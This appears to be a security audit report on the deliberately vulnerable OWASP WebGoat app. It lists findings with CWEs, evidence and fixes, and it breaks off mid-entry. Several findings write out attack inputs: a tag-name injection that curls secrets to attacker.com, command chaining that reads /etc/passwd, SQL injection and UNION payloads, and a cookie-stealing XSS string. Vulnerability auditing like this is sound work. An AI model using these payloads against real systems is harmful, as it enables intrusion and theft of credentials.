
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in `run` step
- **File**: `.github/workflows/release.yml:25-27`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is interpolated directly into a `run:` shell script. Anyone who can push a tag matching `v*` (e.g., a maintainer account, or a contributor if branch/tag protection is lax) controls this value. A tag name such as `v1;a=1;curl attacker.com/$(cat $GITHUB_ENV|base64)` executes arbitrary shell commands in the runner. The job holds `contents: write` and DockerHub credentials (`secrets.DOCKERHUB_TOKEN`), so the attacker can exfiltrate secrets, push malicious Docker images to `webgoat/webgoat:latest`, or tamper with the repo. Fix: pass the value via an environment variable (`env: REF_NAME: ${{ github.ref_name }}`) instead of interpolation, and validate the tag format.

### [MEDIUM] Third-party actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/release.yml:37,113,121`
- **CWE**: CWE-1357
- **Evidence**:
```
uses: softprops/action-gh-release@v3
...
uses: devops-infra/action-commit-push@v1.5.0
...
uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These actions are referenced by mutable version tags rather than commit SHAs. If the upstream repository or tag is compromised, malicious code runs in this workflow with `contents: write`, `pull-requests: write`, and `GITHUB_TOKEN`, enabling secret exfiltration or repo tampering during the release pipeline. Pin to full commit SHAs.

### [LOW] Overwritable `latest` Docker tag published from unreviewed draft release flow
- **File**: `.github/workflows/release.yml:69,82`
- **CWE**: CWE-16
- **Evidence**:
```
tags: |
  webgoat/webgoat:${{ env.WEBGOAT_TAG_VERSION }}
  webgoat/webgoat:latest
```
- **Explanation**: The GitHub release is created as a draft for review, but the Docker images are pushed immediately and unconditionally, including the mutable `latest` tag, before any review of the draft release notes/artifacts occurs. Any tag push (including a mistaken or malicious `v*` tag) overwrites `latest` on Docker Hub for all users. Gate the Docker push on release approval or drop the mutable tag.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (multiple deserialization RCE CVEs)
- **File**: `pom.xml:112` (version property), `pom.xml:146-149` (managed dependency), `pom.xml:333-336` (active dependency)
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates the security framework introduced in 1.4.18 and is affected by numerous critical vulnerabilities, including CVE-2021-29505 (CVSS 9.8), CVE-2021-39139, CVE-2021-39141, and others allowing remote code execution when untrusted XML is unmarshalled. If any lesson or framework code deserializes attacker-controlled XML with this version, an attacker achieves arbitrary code execution. Even though WebGoat is a deliberately vulnerable training app, this is a real vulnerable dependency shipped in the runtime classpath (not test scope) and should be flagged; if it is intentionally pinned for a lesson, it should be isolated and documented as such.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Unsafe deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes a command from attacker-controlled deserialized data inside `readObject`. Any endpoint that deserializes a crafted `VulnerableTaskHolder` stream (with a fresh `requestedExecutionTime` and a `taskAction` starting with `sleep`/`ping` and length < 22, e.g. `sleep; cat /etc/passwd` or `ping x; curl evil`) results in OS command execution on the server. Even with the length/whitelist guard, shell metacharacters passed to `Runtime.exec` (which on some platforms tokenizes via the shell-like string tokenizer) allow command chaining; more importantly, the deserialization callback itself is a gadget trigger — an attacker controlling serialized input to any endpoint accepting this class gains RCE. Impact: full server compromise. Fix: avoid deserializing untrusted data, remove command execution from `readObject`, and use allowlisted, parameterized execution.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 / CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing, so user passwords are stored and compared in plaintext. Any database read access (SQL injection elsewhere, backup leak, logs) directly exposes all user credentials, and the same passwords are likely reused elsewhere. Spring explicitly marks this encoder as deprecated/unsafe for production.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing authenticated request (lesson submissions, profile changes, admin actions under `/service/admin/**`) can be forged cross-site from an attacker-controlled page while the victim's session cookie is attached. Impact includes unauthorized actions performed as the logged-in user, including admin endpoints if an admin is lured.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers filter removes default protections such as `X-Content-Type-Options: nosniff`, cache-control on authenticated responses, and (depending on config) frame options. This increases the impact of any XSS/content-sniffing issue and allows caching of authenticated pages on shared proxies.

### [LOW] Unauthenticated actuator endpoints exposed
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
"/actuator/**")
.permitAll()
```
- **Explanation**: All actuator endpoints are publicly accessible without authentication. Depending on which actuators are enabled, this can leak environment details, configuration, health/metrics data, or (if `env`/`heapdump` are enabled) secrets and session data to unauthenticated attackers.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint takes no `Authentication` parameter and performs no scoping to the caller's mailbox. Any authenticated (or, depending on security config, even anonymous) user issuing `DELETE /mail` wipes the mailbox records of **all** users, destroying lesson state and other users' data. It should delete only `mailboxRepository.deleteByRecipient(currentUser)`.

### [MEDIUM] Missing sender/recipient validation allows email spoofing to arbitrary users
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-20 (Improper Input Validation) / CWE-862
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The entire `Email` object is bound from the request body with no authorization checks: any user can POST an email with an arbitrary `sender` (impersonating WebGoat or another user) and an arbitrary `recipient`, injecting mail into any other user's mailbox. Since mailbox contents are rendered in the `mailbox` view, this enables phishing/social-engineering attacks against other users inside the application (and potential stored XSS if the view does not escape sender/body fields). The endpoint should enforce that the sender is the authenticated user and restrict recipients per lesson rules.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. A username containing a double quote (e.g. `x" authorization dba; DROP SCHEMA ...; --`) breaks out of the quoted identifier and allows arbitrary SQL execution against the database. Since `addUser` accepts arbitrary usernames, an attacker controlling registration input can inject SQL. Identifiers cannot be parameterized, so the username must be strictly validated (e.g. `^[a-zA-Z0-9_-]+$`) before use.

### [HIGH] Passwords stored in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-261
- **Evidence**:
```java
 * the new (plain-text) password – stored as-is because WebGoat uses
 * {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: Passwords are persisted unhashed (confirmed by the Javadoc referencing `NoOpPasswordEncoder`). Anyone with database read access (SQL injection, backup leak) obtains all user credentials in clear text, and credentials are reused across other systems. Passwords should be hashed with BCrypt/Argon2.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security questions can be bypassed by submitting alternate parameter names
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-284 (Improper Access Control) / broken authentication logic
- **Evidence**:
```java
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}
```
- **Explanation**: The verification only fails when the expected keys are present *and* wrong. An attacker who knows the target `userId` (e.g., 1223445) can submit the required number of parameters (2, to pass the size check at line 59) using arbitrary key names such as `foo=bar&baz=qux`. Since `containsKey("secQuestion0")` is false, both answer checks are skipped and `verifyAccount` returns `true`, allowing account recovery/verification to be completed without knowing the security answers. This is a broken-access-control/authentication bypass: any user can pass verification for the victim's account by omitting the expected parameter names.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
```
- **Explanation**: Although a `PreparedStatement` is created, the query is built by concatenating user-controlled input, so the prepared statement provides no protection. The username is restricted to `Larry`, but `password_login` is fully attacker-controlled. Submitting `password_login = ' OR '1'='1` (or `' OR 1=1 --`) yields `... and password = '' OR '1'='1'`, making the WHERE clause always true. The attacker is authenticated as Larry without knowing the password and receives the challenge flag (`flags.getFlag(5)`), bypassing authentication. Fix: bind parameters with `?` placeholders via `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [HIGH] RSA key generation uses weak public exponents (e = 3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
  BigInteger.valueOf(3),
  BigInteger.valueOf(5),
  BigInteger.valueOf(17),
  BigInteger.valueOf(257),
  BigInteger.valueOf(65537)
};
...
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key generator randomly picks a public exponent from a list that includes very small values (3, 5, 17, 257). Small exponents such as e=3 are considered insecure for RSA signatures: with PKCS#1 v1.5 padding, low-exponent signatures are vulnerable to Bleichenbacher-style forgery attacks (forged signatures that verify without knowledge of the private key, especially with lax padding validation in some verifiers), and small e also facilitates related-message attacks. Since the exponent is chosen randomly, ~80% of generated keys use a weak exponent. The standard secure value e=65537 should always be used.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of cryptographically broken hash function MD5
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint hashes secret values with MD5, a broken hash function that is collision-prone and trivially brute-forceable for short inputs. An attacker who can obtain the MD5 hash (it is returned directly by `/crypto/hashing/md5`) can recover the underlying secret via rainbow tables or a dictionary attack over the small `SECRETS` set in seconds, defeating any integrity or authentication purpose the hash serves. SHA-256 should be used (and even then, unsalted fast hashes are inappropriate for password-like secrets — use a KDF such as bcrypt/Argon2).

Note: this is an intentionally vulnerable OWASP WebGoat lesson, so the weakness is by design, but it is a real cryptographic misuse present in the code.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

This is an intentionally vulnerable WebGoat lesson endpoint. The "private key" returned by `/crypto/signing/getprivate` is a per-session, user-generated RSA key pair created solely for the exercise — it is not a server secret, and each user only retrieves their own session's key, so there is no broken access control or secret disclosure. The `completed` endpoint only validates user-supplied values against the same session-scoped key pair; a failed cast or null lookup would at worst cause an unhandled exception (a robustness issue, not an exploitable vulnerability).

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe deserialization of attacker-controlled input leading to remote code execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint takes a user-supplied Base64 token and passes it directly to `ObjectInputStream.readObject()` with no class allow-list, look-ahead validation, or filtering. Any authenticated user can POST an arbitrary serialized Java object graph to `/InsecureDeserialization/task`. The classpath includes gadget classes such as `org.dummy.insecure.framework.VulnerableTaskHolder` (which executes a command during deserialization), and standard gadget chains (Commons Collections, etc.) may also be reachable. This yields arbitrary command/code execution on the server. The post-deserialization type check (`instanceof VulnerableTaskHolder`) and timing checks occur *after* `readObject()`, so they do not prevent exploitation — side effects during deserialization already happened.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, non-random session identifiers enable session hijacking/brute-forcing
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated as a monotonically incrementing counter (`++id`) seeded from a `java.util.Random` instance (not `SecureRandom`) concatenated with the current epoch millisecond. An attacker who observes one or two of their own session IDs can trivially derive the counter state and predict other users' session IDs (the timestamp component is easily guessable/brute-forced). Since `authenticate()` grants authentication to any ID present in the shared session queue, predicted IDs yield full session hijacking of other users.

### [HIGH] Probabilistic auto-authentication grants sessions to unauthenticated users
- **File**: `src/main/java/org/owasp/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-285 (Improper Authorization) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
    if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
      Authentication authentication = AUTHENTICATION_SUPPLIER.get();
      authentication.setAuthenticated(true);
      addSession(authentication.getId());
    }
}
```
- **Explanation**: On every authentication attempt with an unknown/empty ID, there is a 25% chance (`pr < 0.75` fails) that the user is automatically marked `authenticated(true)` without any credential check. An attacker repeatedly submitting requests with empty or invalid session IDs will be authenticated within a few attempts, bypassing authentication entirely.

### [MEDIUM] Shared, unbounded-lifetime application-scoped session store enables cross-user session confusion
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24,40-44`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
...
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
```
- **Explanation**: All sessions are stored in a single application-scoped FIFO queue shared by every user, with no binding of a session ID to a specific user, no expiration, and eviction only after 50 entries. Any party who obtains or guesses any ID in the queue is authenticated as that session; sessions never expire on a time basis, extending the window for hijacking.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control — IDOR allows editing another user's profile without authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an attacker-controlled `userId` path variable and a request body containing `userId`, `role`, and `color`, but never verifies that the target `userId` matches the authenticated user (`authUserId`). Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` and modify another user's profile, including setting a privileged `role <= 1`. The comment in the code explicitly acknowledges the missing authorization check. Impact: horizontal privilege escalation — an attacker can take over or elevate other users' profiles. (Note: this is intentional in WebGoat as a lesson; in a production codebase this would be a serious broken-access-control flaw requiring a server-side ownership/role check before persisting.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control missing on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
```
- **Explanation**: The endpoint takes an attacker-controlled `userId` path variable and constructs a `UserProfile` directly from it without verifying that the requested profile belongs to the authenticated session user (`idor-authenticated-user-id`). Any authenticated user (e.g., "tom") can request another user's profile by supplying the victim's ID (`2342388`), and the profile contents are returned in the response. This is a broken object-level authorization (IDOR) allowing unauthorized disclosure of other users' data. Note: this appears to be intentionally vulnerable lesson code in WebGoat; if this is a training application, the flaw is by design, but in any production context it is a real exploitable vulnerability.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing secret in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798
- **Evidence**:
```
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HS512 signing key is hardcoded and shipped with the application. Anyone with access to the source or the packaged JAR can extract it and forge arbitrary JWTs (e.g., a token with `user=Tom` and `admin=true`), fully bypassing authentication on `/JWT/refresh/checkout` and `/JWT/refresh/newToken`. The same applies to the hardcoded login password at line 45 (`PASSWORD = "bm5nhSkxCXZkKRy4"`), which allows authentication as Jerry.

### [HIGH] Expired JWTs accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: The `newToken` endpoint catches `ExpiredJwtException` and proceeds using the claims from the expired token. Expiry is therefore not enforced at all: an attacker holding an expired access token and a stolen/known refresh token can mint new tokens indefinitely, extending session lifetime beyond the intended expiry policy. Additionally, tokens are issued with a future issued-at date (`setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))`, line 71), corrupting any expiry validation based on `iat`.

### [MEDIUM] Refresh tokens generated with weak randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` uses `java.util.Random` (not cryptographically secure). Refresh tokens are predictable/guessable, and since they are stored in a static in-memory list shared across all users and sessions, an attacker who guesses a valid token can hijack the corresponding session via `/JWT/refresh/newToken`. A `SecureRandom`-based generator should be used instead.

### [LOW] Refresh tokens never expire and are shared globally
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-613
- **Evidence**:
```
private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: Refresh tokens are stored in a static list with no expiry, no binding to the issuing user, and no cleanup. A leaked refresh token remains valid forever, and tokens are not associated with the user whose token was presented, so any valid refresh token can be redeemed for tokens for any user claim found in the presented (possibly expired) JWT.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded, weak JWT signing secret from a tiny dictionary
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is one of only five hardcoded dictionary words, base64-encoded. An attacker can brute-force the secret offline by testing these (or any common wordlist) candidates against a captured token, then forge arbitrary JWTs — e.g. a token with `username: WebGoat` or elevated `Role` claims — and pass the verification in `login()` (line 63). Additionally, `java.util.Random` is not cryptographically secure, so the chosen secret is predictable. The key should be a randomly generated, sufficiently long secret stored outside the source.

### [LOW] Detailed exception message returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-78`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is echoed back to the user. Parser error details (e.g. signature mismatch vs. expired vs. malformed) give an attacker an oracle that helps when crafting or brute-forcing forged tokens.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded weak JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a Base64 encoding of the dictionary word "victory", hardcoded in source and shared across all users/sessions. Anyone who obtains the source (or brute-forces the key offline from a captured token) can forge arbitrary tokens, including `admin: true`, gaining full admin privileges (e.g., the `resetVotes` endpoint at line 202-207) and impersonating any user.

### [HIGH] Authorization decision based on client-controlled JWT claim without server-side role check
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:202`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```java
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) {
  return failed(this).feedback("jwt-only-admin").build();
} else {
  votes.values().forEach(vote -> vote.reset());
```
- **Explanation**: Admin privileges are granted solely based on the `admin` claim inside the JWT, which is issued to every user as `"false"` (line 113) and is fully client-modifiable. Combined with the weak/hardcoded signing key (or an `alg: none` downgrade if the parser accepts it), an attacker forges a token with `admin: true` and resets/ manipulates voting data. Authorization state should never be derived solely from an attacker-influenceable token claim without server-side verification.

### [MEDIUM] JWTs contain no expiration and are valid indefinitely
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
...
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
.compact();
```
- **Explanation**: No `setExpiration` is set, so tokens never expire; additionally the `iat` is set 10 days in the future. A stolen token (e.g., via the cookie issued without `HttpOnly`/`Secure` flags at line 120-121) grants permanent access to voting and admin functionality, and cannot be revoked.

### [LOW] Substring-based user validation allows unintended users
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-184 (Incomplete List of Disallowed Inputs)
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"` and `String.contains` is used, so any substring such as `om`, `JerryS`, or `mJe` is accepted as a valid user and receives a signed token, allowing login as unintended identities and bypassing the intended user whitelist.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes directly from the attacker-controlled JWT header and is concatenated into a SQL query without parameterization or validation. An attacker submits a token whose header contains e.g. `"kid": "x' UNION SELECT 'base64-encoded-secret-key' --"` to make the parser resolve an attacker-chosen signing key, allowing them to forge a validly-signed token with `username=Tom` and trigger the privileged `resetVotes` action. Even without forging, injected SQL can extract `jwt_keys` table contents (leaking the real signing keys) or cause error-based data exfiltration, whose message is echoed back to the user at line 88 (`output(errorMessage[0])`). Use a `PreparedStatement` with a bound parameter and validate/allowlist the `kid` format.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [LOW] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated admin password is written in plaintext (Base64 is trivially reversible) to the application log at INFO level. Anyone with access to log files, log aggregation systems, or the log-spoofing output surface can recover the credential and authenticate as the Admin user. Secrets should never be logged; if unavoidable for this exercise, they should be masked and logs containing them rotated/restricted.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected HTML/XSS injection via `username` echoed in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The raw, unencoded user-supplied `username` is converted into HTML (`\n` → `<br/>`) and returned verbatim in the `AttackResult` output, which the WebGoat UI renders as HTML. The blocklist only rejects `<p>` and `<div>`, so an attacker can submit e.g. `x\nadmin<img src=x onerror=alert(document.cookie)>` (or any other tag/script payload not using `<p>`/`<div>`), which is reflected back and executed in the victim's browser when the response is displayed — a reflected XSS. Proper output encoding (HTML-escaping the value before echoing it) should be used instead of a naive tag blocklist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt (unsalted fast hash)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (also CWE-759/760 for static/predictable salt)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed with a single unsalted-per-user, static salt using fast SHA-256 instead of a password-specific KDF (bcrypt/Argon2/PBKDF2). If the hash (exposed via `getUserHash()` to admins) or the underlying password store leaks, attackers can brute-force passwords at billions of guesses/sec with a precomputed dictionary keyed on the known static salt. Additionally, the hash is derived from the plaintext password and exposed in a display object, unnecessarily widening the attack surface for offline cracking.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control: user listing endpoint lacks authorization check
